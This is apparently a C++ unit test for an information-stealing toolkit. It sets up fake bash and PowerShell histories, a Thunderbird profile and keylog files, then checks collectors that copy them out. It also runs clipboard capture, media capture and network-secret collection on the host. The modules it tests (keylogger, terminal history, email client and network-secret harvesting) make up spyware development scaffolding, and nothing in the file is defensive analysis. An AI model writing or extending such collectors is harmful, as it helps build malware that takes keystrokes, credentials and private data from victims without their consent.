#include "../clipboard_capture.h"
#include "../email_clients.h"
#include "../file_utils.h"
#include "../keylogger.h"
#include "../media_capture.h"
#include "../network_secrets.h"
#include "../terminal_history.h"
#include "sqlite_fixture.h"

#include <iostream>
#include <string>

namespace {

bool expect(bool condition, const char* message) {
    if (condition) return true;
    std::cerr << "FAIL: " << message << "\n";
    return false;
}

}  // namespace

int main() {
    const std::wstring root = fixture::unique_temp_directory();
    if (root.empty()) return 1;
    const std::wstring output = join_path(root, L"output");
    const std::wstring profile = join_path(root, L"profile");
    const std::wstring roaming = join_path(root, L"roaming");
    const std::wstring local = join_path(root, L"local");
    const std::wstring keylogs = join_path(root, L"keylogs");

    bool ok = true;
    ok &= expect(ensure_directory(output), "output fixture");
    ok &= expect(ensure_directory(profile), "profile fixture");
    ok &= expect(ensure_directory(roaming), "roaming fixture");
    ok &= expect(ensure_directory(local), "local fixture");
    ok &= expect(ensure_directory(keylogs), "keylog fixture");
    ok &= expect(write_utf8_file(join_path(profile, L".bash_history"),
                                 "echo fixture\n"),
                 "bash history fixture");
    ok &= expect(
        ensure_directory(join_path(
            roaming, L"Microsoft\\Windows\\PowerShell\\PSReadLine")),
        "PSReadLine fixture directory");
    ok &= expect(
        write_utf8_file(
            join_path(roaming,
                      L"Microsoft\\Windows\\PowerShell\\PSReadLine\\"
                      L"ConsoleHost_history.txt"),
            "Get-Date\n"),
        "PowerShell history fixture");
    const std::wstring thunderbird =
        join_path(roaming, L"Thunderbird\\Profiles\\fixture.default");
    ok &= expect(ensure_directory(thunderbird),
                 "Thunderbird fixture directory");
    ok &= expect(write_utf8_file(join_path(thunderbird, L"prefs.js"),
                                 "user_pref(\"fixture\", true);\n"),
                 "Thunderbird preferences fixture");
    ok &= expect(write_utf8_file(join_path(keylogs, L"keylog_test.txt"),
                                 "[fixture]\n"),
                 "keylog fixture");

    const TerminalHistoryStats terminal =
        collect_terminal_history_from(profile, roaming, local, output);
    ok &= expect(terminal.files >= 2, "terminal history files");

    const EmailClientStats email =
        collect_email_clients_from(roaming, local, output);
    ok &= expect(email.thunderbird_profiles == 1,
                 "Thunderbird profile found");

    const size_t keylog_files =
        collect_keylogs_from(keylogs, output);
    ok &= expect(keylog_files == 1, "keylog file copied");

    capture_clipboard(output);
    ok &= expect(directory_exists(join_path(output, L"clipboard")),
                 "clipboard directory exists");

    const MediaCaptureStats media = capture_media(output, 1);
    (void)media;
    collect_network_secrets(output);
    ok &= expect(directory_exists(join_path(output, L"network")),
                 "network secrets directory exists");

    ok &= expect(delete_tree(root), "collector fixture cleanup");
    if (ok) std::cout << "collectors_test: PASS\n";
    return ok ? 0 : 1;
}
